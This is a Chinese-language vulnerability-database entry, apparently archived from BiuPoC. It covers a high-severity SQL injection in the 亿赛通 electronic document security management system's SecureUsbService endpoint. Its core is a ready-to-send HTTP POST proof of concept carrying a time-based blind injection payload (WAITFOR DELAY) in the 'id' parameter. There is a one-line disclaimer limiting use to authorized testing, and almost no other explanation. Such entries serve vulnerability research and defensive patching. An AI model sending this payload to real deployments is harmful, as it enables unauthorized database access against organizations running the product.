---
title: 亿赛通电子文档安全管理系统 SecureUsbService SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 亿赛通电子文档安全管理系统
published: '2024-05-20'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/08c29c83-8279-4b40-b0eb-f0f4756565d4
biupoc_url: https://poc.biu.life/ti/GovfCVv6QVnXaHOtSoGcTDedlad0eUzWFkcXjsp5wZnzngdxdYXwKvFJL13L5bGjhenWAUeI3wimSNP4V02dT-yimq4CE-DoIJFVfh48R29xUt7gTW8ZRhxQi_JT-H_infwK
references: []
---

# 亿赛通电子文档安全管理系统 SecureUsbService SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GovfCVv6QVnXaHOtSoGcTDedlad0eUzWFkcXjsp5wZnzngdxdYXwKvFJL13L5bGjhenWAUeI3wimSNP4V02dT-yimq4CE-DoIJFVfh48R29xUt7gTW8ZRhxQi_JT-H_infwK) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：亿赛通电子文档安全管理系统
- **收录日期**：2024-05-20
- **PoC 状态**：Public

## 描述

亿赛通电子文档安全管理系统SecureUsbService SQL注入漏洞

## PoC

```http
POST /CDGServer3/device/SecureUsbService;login HTTP/1.1
Host: your-ip
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/70.0.3538.77 Safari/537.36
Content-Type: application/x-www-form-urlencoded

command=DelSecureUsb&id=a';WAITFOR+DELAY+'0:0:5'--
```

独立文件：[`pocs/2024/2024_亿赛通电子文档安全管理系统-secureusbservice-sql注入漏洞.http`](../../pocs/2024/2024_亿赛通电子文档安全管理系统-secureusbservice-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/08c29c83-8279-4b40-b0eb-f0f4756565d4
- 无
